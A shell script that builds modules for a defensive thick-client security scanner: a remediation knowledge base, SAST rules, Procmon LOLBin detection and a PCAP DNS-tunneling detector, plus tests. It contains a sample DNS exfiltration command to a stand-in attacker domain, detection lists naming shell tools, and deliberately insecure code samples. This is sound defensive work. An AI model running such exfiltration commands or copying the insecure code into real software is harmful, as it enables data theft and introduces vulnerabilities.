#!/usr/bin/env bash
set -euo pipefail

cd "$(dirname "$0")"

PYTHON_BIN="./.venv/Scripts/python.exe"
if [ ! -f "$PYTHON_BIN" ]; then
    PYTHON_BIN="python"
fi

echo "[1/5] Creating Developer Remediation Enrichment Engine (analyzer/core/dev_remediation.py)..."
cat <<'PYEOF' > analyzer/core/dev_remediation.py
"""
TIRtcp Developer-Friendly Remediation & Traceability Engine (Phase 2 - Domain 11)
Enriches findings with:
  - Root cause explanation
  - Exact source line reference or binary hex file offset (0x...)
  - Insecure vs. Secure code implementation examples
  - Vendor / Microsoft / CWE documentation references
  - Step-by-step verification command to confirm remediation
"""

from __future__ import annotations

from typing import Any, Dict

REMEDIATION_KNOWLEDGE_BASE: Dict[str, Dict[str, str]] = {
    "TCP-SAST-MEM-001": {
        "root_cause": "Unbounded memory/string copy APIs allow stack or heap buffer overflows when processing untrusted IPC, file, or network input.",
        "insecure_example": 'char buf[128];\nstrcpy(buf, untrusted_input); // No bounds check',
        "secure_example": 'char buf[128];\nstrncpy_s(buf, sizeof(buf), untrusted_input, _TRUNCATE);',
        "vendor_docs": "https://learn.microsoft.com/en-us/cpp/c-runtime-library/security-features-in-the-crt",
        "verification_step": "Recompile with /GS /sdl, re-run TIRtcp static audit, and confirm zero banned CRT imports remain.",
    },
    "TCP-SAST-REG-001": {
        "root_cause": "Application writes configuration or autostart entries to writable registry hives or unquoted service paths.",
        "insecure_example": 'RegSetValueExA(hKey, "Updater", 0, REG_SZ, (BYTE*)"C:\\\\Program Files\\\\My App\\\\svc.exe", len);',
        "secure_example": 'RegSetValueExW(hKey, L"Updater", 0, REG_SZ, (BYTE*)L"\\"C:\\\\Program Files\\\\My App\\\\svc.exe\\"", len);',
        "vendor_docs": "https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicew",
        "verification_step": "Inspect HKLM\\SYSTEM\\CurrentControlSet\\Services\\<ServiceName> ImagePath to verify enclosing double quotes.",
    },
    "TCP-SAST-TMP-001": {
        "root_cause": "Predictable temporary file names in shared directories enable symlink/junction race attacks (CWE-377).",
        "insecure_example": 'tmp_path = "C:\\\\Windows\\\\Temp\\\\app_session.tmp"\nopen(tmp_path, "w").write(token)',
        "secure_example": 'import tempfile\nwith tempfile.NamedTemporaryFile(prefix="app_", delete=True) as tf:\n    tf.write(token)',
        "vendor_docs": "https://cwe.mitre.org/data/definitions/377.html",
        "verification_step": "Monitor file creation in Procmon during execution to confirm %LOCALAPPDATA% randomized temp files are used.",
    },
    "TCP-DAST-PROC-001": {
        "root_cause": "Thick-client spawns command interpreters or LOLBins (cmd.exe, powershell.exe, mshta.exe) as child processes.",
        "insecure_example": 'subprocess.Popen(f"cmd.exe /c {user_arg}", shell=True)',
        "secure_example": 'subprocess.run(["C:\\\\Path\\\\To\\\\Helper.exe", "--mode", "safe"], shell=False, check=True)',
        "vendor_docs": "https://attack.mitre.org/techniques/T1059/",
        "verification_step": "Capture a fresh Procmon trace during workflow execution and verify zero child cmd/powershell processes spawn.",
    },
    "TCP-NET-DNS-001": {
        "root_cause": "High-entropy or excessively long DNS queries indicate potential DNS tunneling / covert C2 exfiltration.",
        "insecure_example": "nslookup <base64_encoded_payload>.attacker-tunnel.example.com",
        "secure_example": "Restrict outbound UDP/TCP 53 to internal enterprise DNS resolvers and block unauthorized external domains.",
        "vendor_docs": "https://attack.mitre.org/techniques/T1071/004/",
        "verification_step": "Re-capture PCAP traffic and confirm DNS queries resolve solely allowlisted corporate domains.",
    },
}


def build_developer_remediation_card(
    rule_key: str,
    affected_location: str,
    priority: str = "High",
) -> Dict[str, Any]:
    kb = REMEDIATION_KNOWLEDGE_BASE.get(rule_key, {})
    return {
        "rule_key": rule_key,
        "traceable_location": affected_location,
        "priority": priority,
        "root_cause": kb.get("root_cause", "Insecure API, configuration, or protocol behavior detected."),
        "insecure_implementation": kb.get("insecure_example", ""),
        "recommended_secure_implementation": kb.get("secure_example", ""),
        "vendor_documentation": kb.get("vendor_docs", "https://cwe.mitre.org/"),
        "verification_steps": kb.get("verification_step", "Apply remediation and re-run TIRtcp to verify finding closure."),
    }
PYEOF

echo "[2/5] Creating Expanded SAST Module with Line & Binary Offset Traceability (analyzer/modules/static_audit/expanded_sast_audit.py)..."
cat <<'PYEOF' > analyzer/modules/static_audit/expanded_sast_audit.py
"""
TIRtcp Expanded Static Application Security Testing (SAST) Module (Phase 2 - Domain 2)
Scans source files (with exact line numbers) and compiled PE/DLL binaries (with hex file offsets 0x...):
  - Unsafe memory / buffer overflow C/C++ APIs (strcpy, strcat, sprintf, gets, wsprintfA)
  - Weak RNGs (rand(), srand(), Math.random())
  - Insecure Windows Registry & unquoted service path strings
  - Insecure temporary file handling & debug/TLS-bypass flags
"""

from __future__ import annotations

import re
from pathlib import Path
from typing import List, Optional, Tuple

from analyzer.core.compliance_loader import ComplianceMapper
from analyzer.core.context import ScanContext
from analyzer.core.dev_remediation import build_developer_remediation_card
from analyzer.core.schema import Confidence, Finding, FindingStatus, Severity

SAST_RULES: List[Tuple[str, str, str, Severity, re.Pattern[bytes], str]] = [
    (
        "TCP-SAST-001",
        "TCP-SAST-MEM-001",
        "Unsafe C/C++ Memory & Buffer-Overflow APIs Detected",
        Severity.HIGH,
        re.compile(rb"\b(?:strcpy|strcat|sprintf|vsprintf|gets|wsprintfA|wcscpy)\b"),
        "Replace banned unbounded string/memory functions with bounds-checked equivalents (strncpy_s, snprintf).",
    ),
    (
        "TCP-SAST-002",
        "TCP-SAST-REG-001",
        "Insecure Windows Registry Autostart or Unquoted Service Path",
        Severity.MEDIUM,
        re.compile(rb"(?:CurrentVersion\\Run|SERVICE_ALL_ACCESS|C:\\Program Files\\[^\"'\r\n]+\s+[^\"'\r\n]+\.exe)", re.IGNORECASE),
        "Quote service binary paths and restrict registry write operations to least-privileged HKCU/HKLM keys.",
    ),
    (
        "TCP-SAST-003",
        "TCP-SAST-TMP-001",
        "Insecure Predictable Temporary File or Debug TLS Bypass Configuration",
        Severity.MEDIUM,
        re.compile(rb"(?:C:\\Windows\\Temp\\[A-Za-z0-9_.-]+|\bmktemp\b|\btmpnam\b|NODE_TLS_REJECT_UNAUTHORIZED\s*=\s*['\"]?0)", re.IGNORECASE),
        "Use OS-randomized per-user temporary files and remove NODE_TLS_REJECT_UNAUTHORIZED=0 / debug flags.",
    ),
]

TEXT_EXTS = {".py", ".js", ".ts", ".cs", ".c", ".cpp", ".h", ".ps1", ".json", ".ini", ".config", ".xml"}
BIN_EXTS = {".exe", ".dll", ".sys", ".ocx"}


def audit_expanded_sast(
    target_path: Path,
    mapper: ComplianceMapper,
    ctx: Optional[ScanContext] = None,
) -> List[Finding]:
    if not target_path.exists():
        return []

    scan_ctx = ctx if ctx is not None else ScanContext(target_path)
    refs = mapper.resolve("TCP-SAST-001") or mapper.resolve("TCP-BIN-001")
    findings: List[Finding] = []

    for rec in scan_ctx.files:
        ext = rec.ext.lower()
        if ext not in TEXT_EXTS and ext not in BIN_EXTS:
            continue
        try:
            raw = rec.read_bytes()
        except OSError:
            continue
        if not raw:
            continue

        is_text = ext in TEXT_EXTS
        for check_id, kb_key, title, sev, rx, remed in SAST_RULES:
            matches = list(rx.finditer(raw))
            if not matches:
                continue

            locations: List[str] = []
            for m in matches[:10]:
                if is_text:
                    line_no = raw.count(b"\n", 0, m.start()) + 1
                    locations.append(f"{rec.path.name}:line {line_no} ({m.group(0).decode('utf-8', errors='replace')[:40]})")
                else:
                    locations.append(f"{rec.path.name}@offset 0x{m.start():08X} ({m.group(0).decode('ascii', errors='replace')[:40]})")

            dev_card = build_developer_remediation_card(kb_key, locations[0], priority=sev.value)
            findings.append(
                Finding(
                    check_id=check_id,
                    title=title,
                    category="Static Application Security Testing (SAST)",
                    status=FindingStatus.FAIL,
                    severity=sev,
                    confidence=Confidence.HIGH,
                    affected_asset=str(rec.path),
                    summary=f"Identified {len(matches)} occurrence(s) with exact {'source line' if is_text else 'binary file offset'} traceability.",
                    evidence={
                        "traceable_locations": locations,
                        "developer_remediation": dev_card,
                    },
                    remediation=remed,
                    compliance_support=refs,
                )
            )

    return findings
PYEOF

echo "[3/5] Creating Expanded DAST Runtime Telemetry Analyzer (analyzer/modules/runtime/expanded_dast_analyzer.py)..."
mkdir -p analyzer/modules/runtime
cat <<'PYEOF' > analyzer/modules/runtime/__init__.py
"""Expanded Dynamic Application Security Testing (DAST) analyzers."""
PYEOF

cat <<'PYEOF' > analyzer/modules/runtime/expanded_dast_analyzer.py
"""
TIRtcp Expanded Dynamic Application Security Testing (DAST) Module (Phase 2 - Domain 3)
Analyzes Procmon CSV / runtime event logs for:
  - Suspicious child-process execution (cmd.exe, powershell.exe, rundll32.exe, mshta.exe)
  - Sensitive registry persistence/policy modifications (RegSetValue on Run/Services/Policies)
  - Application crashes & access violations (WerFault.exe, 0xC0000005)
Produces zero false positives when runtime telemetry is absent.
"""

from __future__ import annotations

import csv
from pathlib import Path
from typing import Any, Dict, List, Optional

from analyzer.core.compliance_loader import ComplianceMapper
from analyzer.core.dev_remediation import build_developer_remediation_card
from analyzer.core.schema import Confidence, Finding, FindingStatus, Severity

LOLBINS = ("cmd.exe", "powershell.exe", "pwsh.exe", "mshta.exe", "rundll32.exe", "regsvr32.exe", "certutil.exe")
SENSITIVE_REG_SUBKEYS = ("\\currentversion\\run", "\\currentcontrolset\\services\\", "\\policies\\system", "\\winlogon")


def audit_expanded_dast_telemetry(
    target_path: Path,
    mapper: ComplianceMapper,
    procmon_csv: Optional[Path] = None,
) -> List[Finding]:
    if procmon_csv is None or not procmon_csv.exists() or not procmon_csv.is_file():
        return []

    refs = mapper.resolve("TCP-HOST-001")
    child_procs: List[Dict[str, str]] = []
    reg_writes: List[Dict[str, str]] = []
    crashes: List[Dict[str, str]] = []

    try:
        with procmon_csv.open("r", encoding="utf-8-sig", errors="replace", newline="") as fh:
            for row in csv.DictReader(fh):
                op = str(row.get("Operation") or "").strip()
                path_val = str(row.get("Path") or "").strip()
                proc_name = str(row.get("Process Name") or "").strip()
                detail = str(row.get("Detail") or "").strip()
                low_path = path_val.lower()

                if op.lower() in ("process create", "process start") and any(lb in low_path for lb in LOLBINS):
                    child_procs.append({"parent": proc_name, "child_path": path_val, "detail": detail[:120]})
                elif op.lower() in ("regsetvalue", "regcreatekey") and any(sk in low_path for sk in SENSITIVE_REG_SUBKEYS):
                    reg_writes.append({"process": proc_name, "registry_path": path_val, "detail": detail[:120]})
                elif "werfault.exe" in proc_name.lower() or "0xc0000005" in detail.lower():
                    crashes.append({"process": proc_name, "operation": op, "detail": detail[:120]})
    except OSError:
        return []

    findings: List[Finding] = []
    if child_procs:
        findings.append(
            Finding(
                check_id="TCP-DAST-001",
                title=f"Runtime Child-Process Execution of Windows LOLBins ({len(child_procs)} event(s))",
                category="Dynamic Application Security Testing (DAST)",
                status=FindingStatus.FAIL,
                severity=Severity.HIGH,
                confidence=Confidence.HIGH,
                affected_asset=str(target_path),
                summary="Target application spawned command shells or script interpreters at runtime.",
                evidence={
                    "child_process_events": child_procs[:20],
                    "developer_remediation": build_developer_remediation_card("TCP-DAST-PROC-001", child_procs[0]["child_path"]),
                },
                remediation="Avoid invoking cmd.exe or powershell.exe via shell execution; use direct Win32/native APIs with strict argument arrays.",
                compliance_support=refs,
            )
        )

    if reg_writes:
        findings.append(
            Finding(
                check_id="TCP-DAST-002",
                title=f"Runtime Modification of Sensitive Windows Registry Keys ({len(reg_writes)} event(s))",
                category="Dynamic Application Security Testing (DAST)",
                status=FindingStatus.OBSERVATION,
                severity=Severity.MEDIUM,
                confidence=Confidence.HIGH,
                affected_asset=str(target_path),
                summary="Application modified startup, service, or policy registry keys during execution.",
                evidence={"registry_events": reg_writes[:20]},
                remediation="Verify registry writes are authorized and protected by administrative ACLs.",
                compliance_support=refs,
            )
        )

    if crashes:
        findings.append(
            Finding(
                check_id="TCP-DAST-003",
                title=f"Runtime Application Crash / Access Violation Observed ({len(crashes)} event(s))",
                category="Dynamic Application Security Testing (DAST)",
                status=FindingStatus.FAIL,
                severity=Severity.HIGH,
                confidence=Confidence.HIGH,
                affected_asset=str(target_path),
                summary="Memory access violation or Windows Error Reporting crash occurred during dynamic execution.",
                evidence={"crash_events": crashes[:10]},
                remediation="Investigate crash dump with WinDbg/AddressSanitizer to eliminate memory corruption vulnerabilities.",
                compliance_support=refs,
            )
        )

    return findings
PYEOF

echo "[4/5] Creating DNS & Network Anomaly Dissector (analyzer/modules/network/dns_and_anomaly_audit.py)..."
cat <<'PYEOF' > analyzer/modules/network/dns_and_anomaly_audit.py
"""
TIRtcp DNS Communication & Network Anomaly Dissector (Phase 2 - Domain 5)
Extracts DNS queries (UDP port 53) from PCAP captures to build a domain inventory
and flag high-entropy DGA / DNS-tunneling subdomains or plaintext Proxy-Authorization headers.
"""

from __future__ import annotations

import math
import struct
from pathlib import Path
from typing import Any, Dict, List, Optional

from analyzer.core.compliance_loader import ComplianceMapper
from analyzer.core.dev_remediation import build_developer_remediation_card
from analyzer.core.schema import Confidence, Finding, FindingStatus, Severity


def _label_entropy(label: str) -> float:
    if not label:
        return 0.0
    freq = {ch: label.count(ch) for ch in set(label)}
    n = len(label)
    return round(-sum((c / n) * math.log2(c / n) for c in freq.values()), 3)


def _parse_dns_qname(dns_payload: bytes) -> Optional[str]:
    if len(dns_payload) < 17:
        return None
    flags = struct.unpack(">H", dns_payload[2:4])[0]
    if flags & 0x8000:  # Response, not query
        return None
    idx = 12
    labels: List[str] = []
    while idx < len(dns_payload):
        ln = dns_payload[idx]
        if ln == 0:
            break
        if ln > 63 or idx + 1 + ln > len(dns_payload):
            return None
        labels.append(dns_payload[idx + 1 : idx + 1 + ln].decode("ascii", errors="ignore"))
        idx += 1 + ln
    return ".".join(labels) if len(labels) >= 2 else None


def audit_dns_and_network_anomalies(
    target_path: Path,
    mapper: ComplianceMapper,
    pcap_path: Optional[Path] = None,
) -> List[Finding]:
    if pcap_path is None or not pcap_path.exists() or not pcap_path.is_file():
        return []

    try:
        raw = pcap_path.read_bytes()
    except OSError:
        return []
    if len(raw) < 24:
        return []

    magic = struct.unpack("<I", raw[:4])[0]
    if magic not in (0xA1B2C3D4, 0xD4C3B2A1):
        return []
    endian = "<" if magic == 0xA1B2C3D4 else ">"

    offset = 24
    queried_domains: set[str] = set()
    suspicious_dns: List[Dict[str, Any]] = []
    proxy_auth_leak = False

    while offset + 16 <= len(raw):
        _, _, incl_len, _ = struct.unpack(f"{endian}IIII", raw[offset : offset + 16])
        offset += 16
        pkt = raw[offset : offset + incl_len]
        offset += incl_len
        if len(pkt) < 42:
            continue
        if b"Proxy-Authorization: Basic" in pkt:
            proxy_auth_leak = True
        eth_type = struct.unpack(">H", pkt[12:14])[0]
        if eth_type != 0x0800:
            continue
        ihl = (pkt[14] & 0x0F) * 4
        proto = pkt[23]
        if proto == 17 and len(pkt) >= 14 + ihl + 8:  # UDP
            src_port, dst_port = struct.unpack(">HH", pkt[14 + ihl : 14 + ihl + 4])
            if dst_port == 53 or src_port == 53:
                qname = _parse_dns_qname(pkt[14 + ihl + 8 :])
                if qname:
                    queried_domains.add(qname)
                    first_lbl = qname.split(".", 1)[0]
                    ent = _label_entropy(first_lbl)
                    if len(first_lbl) >= 40 or (len(first_lbl) >= 16 and ent >= 3.8):
                        suspicious_dns.append({"domain": qname, "subdomain_length": len(first_lbl), "entropy": ent})

    refs = mapper.resolve("TCP-NET-001")
    findings: List[Finding] = []

    if suspicious_dns:
        findings.append(
            Finding(
                check_id="TCP-NET-DNS-001",
                title=f"High-Entropy / Potential DNS Tunneling Queries Detected ({len(suspicious_dns)} query(s))",
                category="Network & Protocol Analysis",
                status=FindingStatus.FAIL,
                severity=Severity.HIGH,
                confidence=Confidence.MEDIUM,
                affected_asset=str(pcap_path),
                summary="Captured DNS traffic contains unusually long or high-entropy subdomains indicative of DGA or DNS exfiltration.",
                evidence={
                    "suspicious_queries": suspicious_dns[:15],
                    "all_queried_domains": sorted(queried_domains)[:30],
                    "developer_remediation": build_developer_remediation_card("TCP-NET-DNS-001", suspicious_dns[0]["domain"]),
                },
                remediation="Enforce corporate DNS resolver policies and inspect anomalous outbound DNS traffic.",
                compliance_support=refs,
            )
        )

    if proxy_auth_leak:
        findings.append(
            Finding(
                check_id="TCP-NET-PRX-001",
                title="Cleartext Basic Proxy-Authorization Header Captured in Traffic",
                category="Network & Protocol Analysis",
                status=FindingStatus.FAIL,
                severity=Severity.HIGH,
                confidence=Confidence.HIGH,
                affected_asset=str(pcap_path),
                summary="Client transmitted Base64-encoded Proxy-Authorization credentials over an unencrypted HTTP tunnel.",
                evidence={"header_detected": "Proxy-Authorization: Basic [REDACTED]"},
                remediation="Use TLS-encrypted proxy connections (HTTPS proxy) or Kerberos/Negotiate authentication.",
                compliance_support=refs,
            )
        )

    return findings
PYEOF

echo "[5/5] Wiring Phase 2 modules into analyzer/tirtcp.py, bumping version to 3.2.0, and adding unit tests..."
"$PYTHON_BIN" - <<'PY'
import re
from pathlib import Path

tp = Path("analyzer/tirtcp.py")
txt = tp.read_text(encoding="utf-8")

if "audit_expanded_sast" not in txt:
    txt = txt.replace(
        "from analyzer.modules.host_offline.windows_posture_audit import audit_windows_security_posture",
        "from analyzer.modules.host_offline.windows_posture_audit import audit_windows_security_posture\n"
        "from analyzer.modules.static_audit.expanded_sast_audit import audit_expanded_sast\n"
        "from analyzer.modules.runtime.expanded_dast_analyzer import audit_expanded_dast_telemetry\n"
        "from analyzer.modules.network.dns_and_anomaly_audit import audit_dns_and_network_anomalies",
        1,
    )

hooks = '''        (
            "Expanded SAST memory, registry & temp-file audit (with line/offset traceability)",
            "TCP-SAST-001",
            str(args.target),
            lambda: audit_expanded_sast(args.target, mapper, ctx=scan_ctx),
        ),
        (
            "Expanded DAST child-process, registry & crash telemetry audit",
            "TCP-DAST-001",
            str(args.target),
            lambda: audit_expanded_dast_telemetry(args.target, mapper, procmon_csv=getattr(args, "procmon_csv", None)),
        ),
        (
            "DNS tunneling & proxy credential anomaly audit",
            "TCP-NET-DNS-001",
            str(args.target),
            lambda: audit_dns_and_network_anomalies(args.target, mapper, pcap_path=getattr(args, "pcap", None)),
        ),'''

anchor = '''        (
            "Windows host security posture audit (UAC, Firewall, Defender, PS policy)",
            "TCP-WIN-001",
            str(args.target),
            lambda: audit_windows_security_posture(args.target, mapper, live_host=getattr(args, "live_host", False), host_posture_json=getattr(args, "host_posture", None)),
        ),'''

if "audit_expanded_sast(" not in txt and anchor in txt:
    txt = txt.replace(anchor, anchor + "\n" + hooks, 1)

tp.write_text(txt, encoding="utf-8")

for vf in [Path("pyproject.toml"), Path("analyzer/core/schema.py"), Path("analyzer/tirtcp.py")]:
    if vf.exists():
        vtxt = re.sub(r"\b3\.1\.0\b", "3.2.0", vf.read_text(encoding="utf-8"))
        vf.write_text(vtxt, encoding="utf-8")

p = Path("tests/test_phase0_and_runtime.py")
ptxt = p.read_text(encoding="utf-8")
test_fn = '''

def test_v320_phase2_expanded_sast_dast_dns_and_dev_remediation(tmp_path: Path) -> None:
    import struct
    from analyzer.modules.static_audit.expanded_sast_audit import audit_expanded_sast
    from analyzer.modules.runtime.expanded_dast_analyzer import audit_expanded_dast_telemetry
    from analyzer.modules.network.dns_and_anomaly_audit import audit_dns_and_network_anomalies

    # 1. Expanded SAST with exact source line & binary hex offset traceability + dev remediation card
    src_c = tmp_path / "parser.c"
    src_c.write_text("int main() {\\n  char b[16];\\n  strcpy(b, argv[1]);\\n}\\n", encoding="utf-8")
    bin_f = tmp_path / "legacy.dll"
    bin_f.write_bytes(b"MZ\\x90\\x00padding_bytes_strcpy_here")
    sast_findings = audit_expanded_sast(tmp_path, _mapper())
    assert len(sast_findings) >= 2
    assert any("line 3" in str(f.evidence) and "developer_remediation" in f.evidence for f in sast_findings)
    assert any("0x00000012" in str(f.evidence) for f in sast_findings)

    # 2. Expanded DAST Procmon child-process LOLBin & registry audit
    pm = tmp_path / "dast_procmon.csv"
    pm.write_text(
        "Time of Day,Process Name,PID,Operation,Path,Result,Detail\\n"
        "11:00:01,TargetApp.exe,500,Process Create,C:\\\\Windows\\\\System32\\\\cmd.exe,SUCCESS,Command line: cmd.exe /c whoami\\n"
        "11:00:02,TargetApp.exe,500,RegSetValue,HKCU\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\\\\App,SUCCESS,Data: C:\\\\App.exe\\n",
        encoding="utf-8",
    )
    dast_findings = audit_expanded_dast_telemetry(tmp_path, _mapper(), procmon_csv=pm)
    assert {f.check_id for f in dast_findings} >= {"TCP-DAST-001", "TCP-DAST-002"}

    # 3. DNS high-entropy tunneling dissector on synthetic UDP/53 PCAP
    dns_q = b"\\x12\\x34\\x01\\x00\\x00\\x01\\x00\\x00\\x00\\x00\\x00\\x00" + b"\\x2ea9f8c7e6d5b4a39281706f5e4d3c2b1a9f8e7d6c5b4a39\\x07example\\x03com\\x00\\x00\\x01\\x00\\x01"
    udp_hdr = struct.pack(">HHHH", 54321, 53, 8 + len(dns_q), 0)
    ip_hdr = b"\\x45\\x00" + struct.pack(">H", 20 + len(udp_hdr) + len(dns_q)) + b"\\x00\\x01\\x00\\x00\\x40\\x11\\x00\\x00\\x7f\\x00\\x00\\x01\\x7f\\x00\\x00\\x01"
    eth_pkt = b"\\xff\\xff\\xff\\xff\\xff\\xff\\x00\\x11\\x22\\x33\\x44\\x55\\x08\\x00" + ip_hdr + udp_hdr + dns_q
    pcap_f = tmp_path / "dns_tunnel.pcap"
    pcap_f.write_bytes(struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1) + struct.pack("<IIII", 1700000000, 0, len(eth_pkt), len(eth_pkt)) + eth_pkt)
    dns_findings = audit_dns_and_network_anomalies(tmp_path, _mapper(), pcap_path=pcap_f)
    assert any(f.check_id == "TCP-NET-DNS-001" for f in dns_findings)
'''
if "test_v320_phase2_expanded_sast_dast_dns_and_dev_remediation" not in ptxt:
    p.write_text(ptxt + test_fn, encoding="utf-8")
    print("  - Added test_v320_phase2_expanded_sast_dast_dns_and_dev_remediation")
PY

"$PYTHON_BIN" -m pytest -v tests/
"$PYTHON_BIN" scripts/code_hygiene_check.py analyzer
echo "[+] TIRtcp v3.2.0 (Phase 2) complete!"